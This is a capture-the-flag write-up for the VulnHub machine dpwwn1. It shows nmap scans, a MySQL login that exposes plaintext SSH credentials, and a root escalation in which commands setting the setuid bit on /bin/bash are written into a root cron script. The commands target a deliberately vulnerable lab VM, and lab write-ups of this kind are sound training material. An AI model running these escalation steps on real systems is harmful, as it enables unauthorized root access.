---
date: 2023-08-05T21:10:08+08:00
title : 'VulnHub-dpwwn1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Sat Aug  5 08:26:15 2023 as: nmap -sT -sC -sV -O -A -p22,80,3306 -o reports/nmap_details.txt 10.1.1.133
Nmap scan report for 10.1.1.133
Host is up (0.020s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 c1:d3:be:39:42:9d:5c:b4:95:2c:5b:2e:20:59:0e:3a (RSA)
|   256 43:4a:c6:10:e7:17:7d:a0:c0:c3:76:88:1d:43:a1:8c (ECDSA)
|_  256 0e:cc:e3:e1:f7:87:73:a1:03:47:b9:e2:cf:1c:93:15 (ED25519)
80/tcp   open  http    Apache httpd 2.4.6 ((CentOS) PHP/5.4.16)
|_http-title: Apache HTTP Server Test Page powered by CentOS
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Apache/2.4.6 (CentOS) PHP/5.4.16
3306/tcp open  mysql   MySQL 5.5.60-MariaDB
| mysql-info:
|   Protocol: 10
|   Version: 5.5.60-MariaDB
|   Thread ID: 5
|   Capabilities flags: 63487
|   Some Capabilities: Support41Auth, ODBCClient, Speaks41ProtocolOld, InteractiveClient, LongPassword, IgnoreSigpipes, DontAllowDatabaseTableColumn, LongColumnFlag, ConnectWithDatabase, SupportsCompression, SupportsTransactions, IgnoreSpaceBeforeParenthesis, Speaks41ProtocolNew, SupportsLoadDataLocal, FoundRows, SupportsMultipleResults, SupportsMultipleStatments, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: i!eYn?-d2h8|,b,R8a`=
|_  Auth Plugin Name: mysql_native_password
MAC Address: 00:0C:29:93:02:FA (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop

# Nmap 7.94 scan initiated Sat Aug  5 08:26:21 2023 as: nmap -sU --top-ports 20 -o reports/nmap_udp.txt 10.1.1.133
Nmap scan report for 10.1.1.133
Host is up (0.078s latency).

PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   closed        netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  closed        ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
MAC Address: 00:0C:29:93:02:FA (VMware)

$ mysql -h 10.1.1.133 -uroot -p
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 3
Server version: 5.5.60-MariaDB MariaDB Server

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| ssh                |
+--------------------+
4 rows in set (14.276 sec)

MariaDB [(none)]> use ssh;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [ssh]> show tables;
+---------------+
| Tables_in_ssh |
+---------------+
| users         |
+---------------+
1 row in set (0.008 sec)

MariaDB [ssh]> select * from users;
+----+----------+---------------------+
| id | username | password            |
+----+----------+---------------------+
|  1 | mistic   | testP@$$swordmistic |
+----+----------+---------------------+
1 row in set (4.678 sec)

$ ssh mistic@10.1.1.133
mistic@10.1.1.133's password: testP@$$swordmistic
Last login: Thu Aug  1 14:41:37 2019 from 192.168.30.14
[mistic@dpwwn-01 home]$ id
```

uid=1000(mistic) gid=1000(mistic) 组=1000(mistic) 环境=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023

```text
[mistic@dpwwn-01 home]$ cat /etc/crontab
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=root

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed

*/3 *  * * *  root  /home/mistic/logrot.sh
```

写入

```text
cp /bin/bash /bin/bash.bak
chmod u+s /bin/bash

[mistic@dpwwn-01 ~]$ /bin/bash -p
bash-4.2# id
```

uid=1000(mistic) gid=1000(mistic) euid=0(root) 组=1000(mistic) 环境=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023

```text
bash-4.2# cat dpwwn-01-FLAG.txt

Congratulation! I knew you can pwn it as this very easy challenge.

Thank you.


64445777
6e643634
37303737
37373665
36347077
776e6450
4077246e
33373336
36359090
```
